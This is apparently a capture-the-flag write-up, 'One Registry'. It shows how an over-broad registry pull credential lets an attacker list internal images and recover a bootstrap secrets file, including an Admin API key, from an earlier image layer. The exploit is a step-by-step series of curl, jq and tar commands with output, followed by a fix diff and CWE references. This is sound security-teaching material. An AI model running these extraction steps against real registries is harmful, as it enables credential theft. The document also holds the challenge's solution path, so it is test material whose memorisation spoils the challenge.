# 8 One Registry

<!-- flag: FLAG_08 -->

## Summary

The agent installation bundle hands customers a "read-only pull credential for the agent image".
It can read every repository in the registry, including an old `cell/api` image whose build added a
file with the platform's bootstrap secrets in one layer and deleted it in the next. Deleting a file
in a later layer does not remove it from the image.

- **Finding:** F11
- **Severity:** Critical: a credential given to every customer leads to an Admin key
- **CWE:** CWE-540 Inclusion of Sensitive Information in Source Code (here: in an image layer)

## Where to look

The registry has no auth of its own; the proxy decides who may do what. The pull credential's
router allows every read under `/v2/`, not just `agent/agent`:

<!-- source: services/proxy/registry.yml.tmpl:21-26 -->
```yaml
    registry-pull:
      entryPoints: [registry]
      rule: '(Method(`GET`) || Method(`HEAD`)) && PathPrefix(`/v2/`)'
      middlewares: [registry-auth-pull]
      service: registry
      priority: 200
```

The old image is pushed by the seed with five layers. The fourth adds `hoppa.env`, the fifth
deletes it:

<!-- source: services/seed/seed_registry.py:145-153 -->
```python
    digest = reg.push_image(
        "cell/api", "1.8",
        [os_layer(), python_layer(), tree_layer("api", {"app/VERSION": b"1.8.4\n"}),
         tar_layer({"app/seed/hoppa.env": hoppa_env()}), tar_layer({}, whiteouts=("app/seed/hoppa.env",))],
        api_config("1.8", iso(97)),
        history=["debian base", "pip install -r requirements.txt", "COPY app/ /app/app/",
                 "COPY seed/hoppa.env /app/seed/hoppa.env",
                 "RUN python -m app.bootstrap --env /app/seed/hoppa.env && rm /app/seed/hoppa.env"],
    )
```

## Normal behaviour

The bundle's credential pulls the agent image and cannot push:

```bash
REGISTRY=http://pipelyn.localhost:5000
AUTH="agent-pull:$(sed -n 's/^ *password: *//p' player/generated/agent-bundle.md)"
OCI='Accept: application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json'
curl -s -o /dev/null -w 'pull agent/agent:1.9  %{http_code}\n' -u "$AUTH" -H "$OCI" "$REGISTRY/v2/agent/agent/manifests/1.9"
curl -s -o /dev/null -w 'push agent/agent:evil  %{http_code}\n' -u "$AUTH" -X PUT "$REGISTRY/v2/agent/agent/manifests/evil"
curl -s -o /dev/null -w 'catalog, no login  %{http_code}\n' "$REGISTRY/v2/_catalog"
```

```text
pull agent/agent:1.9  200
push agent/agent:evil  401
catalog, no login  401
```

## Exploit

Ask the registry what else there is:

```bash
curl -s -u "$AUTH" "$REGISTRY/v2/_catalog" | jq -c .
curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/tags/list" | jq -c .
```

```text
{"repositories":["agent/agent","cell/api","ci/advisory-db"]}
{"name":"cell/api","tags":["1.8","1.9"]}
```

An older tag of the cell's API. Its config records how each layer was built:

```bash
MANIFEST=$(curl -s -u "$AUTH" -H "$OCI" "$REGISTRY/v2/cell/api/manifests/1.8")
CONFIG=$(jq -r .config.digest <<<"$MANIFEST")
curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$CONFIG" | jq -r '.history[].created_by'
```

```text
debian base
pip install -r requirements.txt
COPY app/ /app/app/
COPY seed/hoppa.env /app/seed/hoppa.env
RUN python -m app.bootstrap --env /app/seed/hoppa.env && rm /app/seed/hoppa.env
```

The `rm` in the last step only adds a layer that marks the file deleted. Download the layers and
look for the seed folder:

```bash
L=$(mktemp -d)
i=0
for digest in $(jq -r '.layers[].digest' <<<"$MANIFEST"); do
  i=$((i + 1))
  curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$digest" -o "$L/layer$i.tar.gz"
  echo "layer $i: $(tar -tzf "$L/layer$i.tar.gz" | grep -c .) entries  $(tar -tzf "$L/layer$i.tar.gz" | grep 'seed/.' | tr '\n' ' ')"
done
```

```text
layer 1: 6 entries
layer 2: 53 entries
layer 3: 45 entries
layer 4: 3 entries  app/seed/hoppa.env
layer 5: 3 entries  app/seed/.wh.hoppa.env
```

Layer 5 holds a whiteout, `.wh.hoppa.env`, which hides the file in a running container. Layer 4
still has it:

```bash
tar -xzOf "$L/layer4.tar.gz" app/seed/hoppa.env
```

```text
# Bootstrap for tenant hoppa (cell provisioning, release 1.8).
# Read once by `python -m app.bootstrap` during the build.
TENANT=hoppa
BOOTSTRAP_ACCOUNT=ops-bootstrap@hoppa.ctf
ADMIN_API_KEY=pk_…
BOOTSTRAP_TICKET=OPS-1187
BOOTSTRAP_APPROVAL=PIPE{one_registry_…}
```

The approval code is the flag. The Admin key opens the next challenges. It still works, because
nobody rotated it after the image was built:

```bash
ADMIN=$(tar -xzOf "$L/layer4.tar.gz" app/seed/hoppa.env | sed -n 's/^ADMIN_API_KEY=//p')
curl -s "http://pipelyn.localhost:8080/api/v1/workspaces/hr/connections" -H "Authorization: Bearer $ADMIN" \
  | jq -r '.[].name'
```

```text
crm-prod
hr-sftp
```

With `podman` or `docker` you get the same result by pulling `cell/api:1.8` and saving it
(`podman save`), which keeps every layer.

## Why it works

Two mistakes compound. The image build put a secret in a layer and "removed" it later: layers are
append-only, so the secret ships with the image forever. And the registry's access control has one
read permission for everything, so a credential meant for one public-ish image reads the platform's
internal images as well.

## Fix

Scope the pull credential to the repository it is for:

```diff
--- a/services/proxy/registry.yml.tmpl
+++ b/services/proxy/registry.yml.tmpl
@@
     registry-pull:
       entryPoints: [registry]
-      rule: '(Method(`GET`) || Method(`HEAD`)) && PathPrefix(`/v2/`)'
+      rule: '(Method(`GET`) || Method(`HEAD`)) && (Path(`/v2/`) || PathPrefix(`/v2/agent/agent/`))'
       middlewares: [registry-auth-pull]
```

Then deal with the image itself: rotate the Admin key and the approval code (they are burned),
delete `cell/api:1.8`, and pass build secrets with `RUN --mount=type=secret` instead of `COPY`, so
they never enter a layer. A secret scanner on pushed layers catches the next one.

## In real life

- Pentest finding **F11**.
- CWE-540 Inclusion of Sensitive Information in Source Code; CWE-284 Improper Access Control for
  the registry credential.
- OWASP Top 10 CI/CD Security Risks: CICD-SEC-6 Insufficient Credential Hygiene. OWASP API Security
  Top 10 2023: API8:2023 Security Misconfiguration.
